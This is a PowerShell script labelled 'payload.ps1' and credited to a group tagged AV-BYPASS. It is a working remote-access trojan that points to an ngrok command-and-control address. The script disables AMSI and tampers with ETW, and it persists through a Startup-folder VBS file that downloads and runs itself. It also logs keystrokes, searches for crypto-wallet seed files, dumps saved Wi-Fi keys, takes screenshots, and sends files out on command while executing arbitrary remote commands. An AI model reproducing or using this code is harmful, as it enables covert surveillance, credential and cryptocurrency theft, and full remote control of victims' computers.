# payload.ps1 - @RedLineCyberAU 2025 (AV-BYPASS)
$C2 = "https://714c3a767e6d.ngrok-free.app"  # ← YOUR NGROK
$ID = "$env:COMPUTERNAME-$env:USERNAME"

# --- AMSI + ETW BYPASS ---
$a=[Ref].Assembly.GetTypes();Foreach($b in $a) {if ($b.Name -like "*iUtils") {$c=$b}}
$d=$c.GetFields('NonPublic,Static');Foreach($e in $d) {if ($e.Name -like "*Context") {$e.SetValue($null,$null)}}
[System.Diagnostics.Eventing.EventProvider]::SetActivityId([Guid]::NewGuid())

# --- PERSISTENCE (IN-MEMORY) ---
$p = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\sys.vbs"
$vbs = "Set WshShell = CreateObject(""WScript.Shell""): WshShell.Run ""powershell -w hidden -ep bypass -c IEX (New-Object Net.WebClient).DownloadString('$C2/payload.ps1')"", 0"
if (!(Test-Path $p)) { $vbs | Out-File $p -Encoding ASCII }

# --- OBFUSCATED KEYLOGGER ---
Start-Job -ScriptBlock {
    $k = @()
    $a = Add-Type -MemberDefinition '[DllImport("user32.dll")] public static extern int GetAsyncKeyState(int vKey);' -Name "Win32" -Namespace API -PassThru
    while ($true) {
        for ($i=8; $i -le 254; $i++) {
            if ($a::GetAsyncKeyState($i) -eq -32767) {
                $k += [char]$i
                if ($k.Count -gt 10) {
                    (Invoke-WebRequest "$using:C2/keys.txt" -Method POST -Body ($k -join '') -UseBasicParsing) | Out-Null
                    $k = @()
                }
            }
        }
        Start-Sleep -Milliseconds 100
    }
}

# --- ENCRYPTED WALLET PATHS ---
$paths = @(
    "QXBwRGF0YVxNZXRhTWFzaw==",  # AppData\MetaMask
    "QXBwRGF0YVxFeG9kdXM=",
    "QXBwRGF0YVxUcnVzdCBXYWxsZXQ=",
    "QXBwRGF0YVxQaGFudG9t",
    "QXBwRGF0YVxSb25pbg=="
) | ForEach-Object { [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($_)) }

# --- MAIN LOOP (OBFUSCATED) ---
while ($true) {
    try {
        $cmd = (IWR "$C2/cmd.txt" -UseBasicParsing).Content.Trim()
        if ($cmd -eq "WAIT" -or $cmd -eq "") { Start-Sleep -Seconds 7; continue }
        if ($cmd -eq "EXIT") { exit }

        $out = switch -Regex ($cmd) {
            "VIEW (.*)" { $p=$Matches[1]; if (Test-Path $p) { ls $p -Recurse | Out-String } else { "NOTFOUND" } }
            "DELETE (.*)" { $p=$Matches[1]; if (Test-Path $p) { rm $p -Force -Recurse; "DELETED" } else { "NOTFOUND" } }
            "EXFIL (.*)" {
                $p=$Matches[1]; if (Test-Path $p) {
                    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($p))
                    $n = [IO.Path]::GetFileName($p)
                    IWR "$C2/exfil" -Method POST -Body "BASE64:$b64" -Headers @{"X-Filename"=$n} -UseBasicParsing | Out-Null
                    "SENT: $n"
                } else { "NOTFOUND" }
            }
            "SCREENSHOT" {
                Add-Type -A System.Windows.Forms
                $b = New-Object Drawing.Bitmap 1920,1080
                $g = [Drawing.Graphics]::FromImage($b)
                $g.CopyFromScreen(0,0,0,0,$b.Size)
                $ms = New-Object IO.MemoryStream
                $b.Save($ms, [Drawing.Imaging.ImageFormat]::Png)
                $b64 = [Convert]::ToBase64String($ms.ToArray())
                $n = "ss_$(Get-Date -f 'yyyyMMdd_HHmmss').png"
                IWR "$C2/exfil" -Method POST -Body "BASE64:$b64" -Headers @{"X-Filename"=$n} -UseBasicParsing | Out-Null
                "SENT: $n"
            }
            "CRYPTO" {
                $f = @(); foreach ($w in "$env:APPDATA\$paths") {
                    ls $w -Recurse -Include "*seed*","*wallet*","logins.json" -ErrorAction SilentlyContinue | % { $f += $_.FullName }
                }
                if ($f) { $f -join "`n" } else { "NONE" }
            }
            "WIFI" {
                $w = netsh wlan show profiles | ? {$_ -match "All User Profile"} | % {
                    $n = $_.Split(":")[1].Trim(); netsh wlan show profile $n key=clear
                }
                $w | Out-File "$env:TEMP\w.txt"
                $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:TEMP\w.txt"))
                IWR "$C2/exfil" -Method POST -Body "BASE64:$b64" -Headers @{"X-Filename"="wifi.txt"} -UseBasicParsing | Out-Null
                "SENT: wifi.txt"
            }
            default { IEX $cmd 2>&1 | Out-String }
        }
        IWR "$C2/log.txt" -Method POST -Body "[$ID] $out" -UseBasicParsing | Out-Null
    } catch {}
    Start-Sleep -Seconds 7
}